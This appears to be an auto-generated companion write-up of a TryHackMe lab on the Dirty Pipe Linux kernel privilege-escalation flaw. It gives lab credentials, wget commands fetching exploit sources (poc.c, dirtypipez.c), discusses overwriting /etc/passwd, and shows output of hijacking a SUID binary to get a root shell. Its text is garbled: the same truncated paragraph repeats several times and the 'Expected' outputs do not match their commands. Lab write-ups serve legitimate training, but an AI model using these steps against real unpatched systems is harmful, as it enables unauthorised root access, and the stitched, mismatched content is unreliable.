# Dirty Pipe

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9DF3F5F4A3047E87`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Dirty Pipe.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Dirty%20Pipe.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Before continuing with this task, it is important to note that Dirty Pipe has been fixed in Linux kernel versions 5.16.11, 5.15.25 and 5.10.102, so if you use or manage any Linux (or Android) devices, make sure that they are running a kernel greater than one of these versions! The smallest unit of memory controlled by the CPU is called a page — these are usually about 4Kib in modern systems. Of relevance to this room, pages are used when reading and writing files from the disk, although they have many other uses. The part of the kernel that manages pages is referred to as the page cache. ==The vulnerability arises because of how the kernel implements *pipes*== You will likely be familiar with the idea of "anonymous pipes" — these are featured in most shell scripting languages and allow you to pass data between two processes, usually with the pipe character (|). Pipes are characterised as

## Concept

Before continuing with this task, it is important to note that Dirty Pipe has been fixed in Linux kernel versions 5.16.11, 5.15.25 and 5.10.102, so if you use or manage any Linux (or Android) devices, make sure that they are running a kernel greater than one of these versions! The smallest unit of memory controlled by the CPU is called a page — these are usually about 4Kib in modern systems. Of relevance to this room, pages are used when reading and writing files from the disk, although they have many other uses. The part of the kernel that manages pages is referred to as the page cache. ==The vulnerability arises because of how the kernel implements *pipes*== You will likely be familiar with the idea of "anonymous pipes" — these are featured in most shell scripting languages and allow you to pass data between two processes, usually with the pipe character (|). Pipes are characterised as

## Objective

Reproduce the documented solution for Dirty Pipe and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ssh
- ssh (command 2)
- ssh (command 3)
- restoring the /etc/passwd file

## Tools

wget, python, file, openssl

## Phases

### analysis: ssh

tryhackme:TryHackMe123! Bearing in mind that the exploit won't let us create files (we can only overwrite information in existing files), we first need to find a file our user can read, but that still allows us to elevate our privileges. The obvious easy choice in these conditions is /etc/passwd. Whilst password hashes are usually stored in the restricted-access /etc/shadow in modern Linux systems (as opposed to being stored traditionally in /etc/passwd), most Linux variants do still check to se

```bash
python3 -m http.server
```

**Expected:** su muiri

### analysis: ssh (command 2)

tryhackme:TryHackMe123! Bearing in mind that the exploit won't let us create files (we can only overwrite information in existing files), we first need to find a file our user can read, but that still allows us to elevate our privileges. The obvious easy choice in these conditions is /etc/passwd. Whilst password hashes are usually stored in the restricted-access /etc/shadow in modern Linux systems (as opposed to being stored traditionally in /etc/passwd), most Linux variants do still check to se

```bash
wget http://{target_ip}:8000/poc.c
```

**Expected:** su muiri

### analysis: ssh (command 3)

tryhackme:TryHackMe123! Bearing in mind that the exploit won't let us create files (we can only overwrite information in existing files), we first need to find a file our user can read, but that still allows us to elevate our privileges. The obvious easy choice in these conditions is /etc/passwd. Whilst password hashes are usually stored in the restricted-access /etc/shadow in modern Linux systems (as opposed to being stored traditionally in /etc/passwd), most Linux variants do still check to se

```bash
wget http://{target_ip}:8000/dirtypipez.c
```

**Expected:** su muiri

### analysis: restoring the /etc/passwd file

cat /etc/passwd

**Expected:** > [+] hijacking suid binary..
[+] dropping suid shell..
[+] restoring suid binary..
[+] popping root shell.. (dont forget to clean up /tmp/sh ;))# whoami
root

`Remove the SUID binary created by the script (/tmp/sh).`

### analysis: restoring the /etc/passwd file (command 2)

cat /etc/passwd

**Expected:** > [+] hijacking suid binary..
[+] dropping suid shell..
[+] restoring suid binary..
[+] popping root shell.. (dont forget to clean up /tmp/sh ;))# whoami
root

`Remove the SUID binary created by the script (/tmp/sh).`

### analysis: restoring the /etc/passwd file (command 3)

cat /etc/passwd

**Expected:** > [+] hijacking suid binary..
[+] dropping suid shell..
[+] restoring suid binary..
[+] popping root shell.. (dont forget to clean up /tmp/sh ;))# whoami
root

`Remove the SUID binary created by the script (/tmp/sh).`

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Dirty Pipe.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Dirty%20Pipe.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
